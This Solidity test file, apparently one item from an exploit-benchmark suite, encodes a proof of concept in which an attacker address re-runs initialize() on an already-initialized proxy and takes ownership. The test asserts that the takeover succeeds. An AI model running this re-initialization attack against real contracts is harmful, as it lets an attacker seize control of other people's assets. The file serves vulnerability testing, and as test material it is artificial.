// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L10_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address ownerBefore = blueprint.owner();

        // Attacker attempts to re-initialize the already-initialized proxy.
        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitialize", address(blueprint), data);

        // Harmful outcome: attacker gains ownership via re-initialization.
        assertTrue(ok, "reinitialize did not succeed (no vulnerability)");
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");
        assertTrue(ownerBefore != attacker, "owner unchanged");
    }
}
